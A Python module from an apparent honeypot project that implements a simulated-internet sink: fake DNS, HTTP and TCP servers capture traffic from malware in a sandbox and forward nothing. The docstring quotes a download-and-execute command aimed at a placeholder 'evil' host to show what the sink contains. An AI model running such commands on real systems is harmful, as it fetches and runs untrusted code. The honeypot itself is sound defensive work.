"""sink.py — Simulated-internet sink for the Grounded-Deception honeypot.

Purpose (safety-critical, enforces the No-egress property):
    The grounded sandbox has NO route to the real internet. Every outbound
    request the attacker/malware makes is transparently answered by this sink:
      * DNS  -> every name resolves to the sink IP (so resolution "works")
      * HTTP -> every path returns benign canned bytes (so wget/curl "works")
      * TCP  -> every connection (incl. IRC/C2 ports) is accepted, its opening
                bytes captured, and NOTHING is ever forwarded upstream.

    Result: ``wget http://evil/x && ./x`` proceeds far enough to be intelligence-
    rich, C2 handshakes are captured, and the real evil host is never contacted.

Dependency-free (stdlib only) and unit-tested (see tests/test_sink.py). Ports are
configurable so it can be tested on unprivileged ports.
"""
from __future__ import annotations

import argparse
import json
import socket
import socketserver
import struct
import threading
import time
from dataclasses import dataclass, field
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from typing import Any

from grounded_deception.logging_utils import configure_logging, get_logger

log = get_logger(__name__)


# --------------------------------------------------------------------------
# Capture log — append-only JSONL. In production this points at the separate,
# sandbox-unreachable collector; the sandbox cannot read or tamper with it. The
# file handle is kept open (not reopened per record) so high-volume capture does
# not pay an open()/close() per line.
# --------------------------------------------------------------------------
class CaptureLog:
    def __init__(self, path: str | None = None) -> None:
        self._path = Path(path) if path else None
        self._lock = threading.Lock()
        self._fh = None
        if self._path is not None:
            self._path.parent.mkdir(parents=True, exist_ok=True)
            self._fh = self._path.open("a", encoding="utf-8")
        self.records: list[dict] = []  # kept in-memory too (used by tests)

    def emit(self, kind: str, **fields: Any) -> dict:
        rec = {"ts": time.time(), "kind": kind, **fields}
        with self._lock:
            self.records.append(rec)
            if self._fh is not None:
                self._fh.write(json.dumps(rec) + "\n")
                self._fh.flush()
        return rec

    def close(self) -> None:
        with self._lock:
            if self._fh is not None:
                self._fh.close()
                self._fh = None


# --------------------------------------------------------------------------
# DNS sink — minimal, correct A responder. Answers every A query with sink_ip.
# --------------------------------------------------------------------------
def _parse_qname(data: bytes, offset: int = 12) -> tuple[str, int]:
    """Return (qname, index_just_past_qname_null). Labels only (no compression
    in queries)."""
    labels: list[str] = []
    i = offset
    while True:
        if i >= len(data):
            raise ValueError("truncated DNS question")
        length = data[i]
        if length == 0:
            i += 1
            break
        i += 1
        labels.append(data[i:i + length].decode("latin-1"))
        i += length
    return ".".join(labels), i


def build_dns_response(query: bytes, sink_ip: str) -> tuple[bytes, str, int]:
    """Build a DNS response that points an A query at ``sink_ip``.

    Returns (response_bytes, qname, qtype). For non-A qtypes we return a valid
    NOERROR response with zero answers (still lets us log the lookup).
    """
    if len(query) < 12:
        raise ValueError("short DNS packet")
    txid = query[:2]
    qname, qend = _parse_qname(query, 12)
    qtype, _qclass = struct.unpack(">HH", query[qend:qend + 4])
    question = query[12:qend + 4]

    A_RECORD = 1
    is_a = qtype in (A_RECORD, 255)  # A or ANY
    ancount = 1 if is_a else 0

    header = txid + struct.pack(">HHHHH", 0x8180, 1, ancount, 0, 0)
    resp = header + question
    if is_a:
        resp += struct.pack(">H", 0xC00C)          # name pointer to question
        resp += struct.pack(">HH", A_RECORD, 1)     # TYPE=A, CLASS=IN
        resp += struct.pack(">I", 60)               # TTL
        resp += struct.pack(">H", 4)                # RDLENGTH
        resp += socket.inet_aton(sink_ip)           # RDATA
    return resp, qname, qtype


class _DNSHandler(socketserver.BaseRequestHandler):
    def handle(self) -> None:
        data, sock = self.request
        server: DNSSink = self.server  # type: ignore[assignment]
        try:
            resp, qname, qtype = build_dns_response(data, server.sink_ip)
            server.log.emit("dns", src=self.client_address[0], qname=qname, qtype=qtype)
            sock.sendto(resp, self.client_address)
        except Exception as exc:  # never crash the sink on a malformed packet
            server.log.emit("dns_error", src=self.client_address[0], error=str(exc))


class DNSSink(socketserver.ThreadingUDPServer):
    allow_reuse_address = True

    def __init__(self, bind: tuple[str, int], sink_ip: str, log: CaptureLog) -> None:
        super().__init__(bind, _DNSHandler)
        self.sink_ip = sink_ip
        self.log = log


# --------------------------------------------------------------------------
# HTTP sink — serves benign bytes for any path; captures method/path/body.
# --------------------------------------------------------------------------
BENIGN_BODY = b"# served by simulated-internet sink\n"


class _HTTPHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _log(self, body: bytes = b"") -> None:
        self.server.log.emit(  # type: ignore[attr-defined]
            "http",
            src=self.client_address[0],
            method=self.command,
            path=self.path,
            host=self.headers.get("Host", ""),
            ua=self.headers.get("User-Agent", ""),
            body_len=len(body),
        )

    def _respond(self, body: bytes) -> None:
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def do_GET(self) -> None:
        self._log()
        self._respond(BENIGN_BODY)

    def do_HEAD(self) -> None:
        self._log()
        self._respond(BENIGN_BODY)

    def do_POST(self) -> None:
        length = int(self.headers.get("Content-Length", 0) or 0)
        body = self.rfile.read(length) if length else b""
        self._log(body)
        self._respond(BENIGN_BODY)

    def log_message(self, *_args) -> None:  # silence stderr spam
        pass


class HTTPSink(ThreadingHTTPServer):
    allow_reuse_address = True

    def __init__(self, bind: tuple[str, int], log: CaptureLog) -> None:
        super().__init__(bind, _HTTPHandler)
        self.log = log


# --------------------------------------------------------------------------
# TCP catch-all — accepts any connection (IRC/C2/etc.), captures opening bytes,
# optionally emits a minimal IRC-ish banner so bots proceed. Never forwards.
# --------------------------------------------------------------------------
IRC_PORTS = {6660, 6661, 6662, 6663, 6664, 6665, 6666, 6667, 6668, 6669, 7000}


class _TCPHandler(socketserver.BaseRequestHandler):
    def handle(self) -> None:
        server: TCPCatchAll = self.server  # type: ignore[assignment]
        conn = self.request
        conn.settimeout(2.0)
        local_port = conn.getsockname()[1]
        try:
            if local_port in IRC_PORTS:
                conn.sendall(b":sink NOTICE * :sink\r\n")
            data = b""
            try:
                data = conn.recv(4096)
            except TimeoutError:
                pass
            server.log.emit(
                "tcp",
                src=self.client_address[0],
                dport=local_port,
                opening_bytes=data[:512].hex(),
            )
        except Exception as exc:
            server.log.emit("tcp_error", src=self.client_address[0], error=str(exc))
        finally:
            try:
                conn.close()
            except OSError:
                pass


class TCPCatchAll(socketserver.ThreadingTCPServer):
    allow_reuse_address = True

    def __init__(self, bind: tuple[str, int], log: CaptureLog) -> None:
        super().__init__(bind, _TCPHandler)
        self.log = log


# --------------------------------------------------------------------------
# Orchestration helper
# --------------------------------------------------------------------------
@dataclass
class Sink:
    sink_ip: str = "10.7.0.1"
    dns_port: int = 53
    http_port: int = 80
    tcp_ports: tuple[int, ...] = (23, 21, 6667, 7000, 8080)
    log_path: str | None = None
    log: CaptureLog = field(default_factory=CaptureLog)
    _servers: list = field(default_factory=list)
    _threads: list = field(default_factory=list)

    def __post_init__(self) -> None:
        if self.log_path and self.log._path is None:
            self.log = CaptureLog(self.log_path)

    def start(self, bind_host: str = "0.0.0.0") -> None:
        self._servers.append(DNSSink((bind_host, self.dns_port), self.sink_ip, self.log))
        self._servers.append(HTTPSink((bind_host, self.http_port), self.log))
        for p in self.tcp_ports:
            self._servers.append(TCPCatchAll((bind_host, p), self.log))
        for s in self._servers:
            t = threading.Thread(target=s.serve_forever, daemon=True)
            t.start()
            self._threads.append(t)

    def stop(self) -> None:
        for s in self._servers:
            s.shutdown()
            s.server_close()
        self._servers.clear()
        self.log.close()


def main(argv: list[str] | None = None) -> None:
    ap = argparse.ArgumentParser(description="Simulated-internet sink")
    ap.add_argument("--sink-ip", default="10.7.0.1")
    ap.add_argument("--dns-port", type=int, default=53)
    ap.add_argument("--http-port", type=int, default=80)
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--log", default="sink_capture.jsonl")
    args = ap.parse_args(argv)
    configure_logging()
    sink = Sink(sink_ip=args.sink_ip, dns_port=args.dns_port, http_port=args.http_port,
                log_path=args.log)
    sink.start(bind_host=args.bind)
    log.info("sink up: DNS/:%d HTTP/:%d sink_ip=%s", args.dns_port, args.http_port, args.sink_ip)
    log.info("all names resolve here; all downloads return benign bytes; nothing egresses.")
    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        sink.stop()


if __name__ == "__main__":
    main()
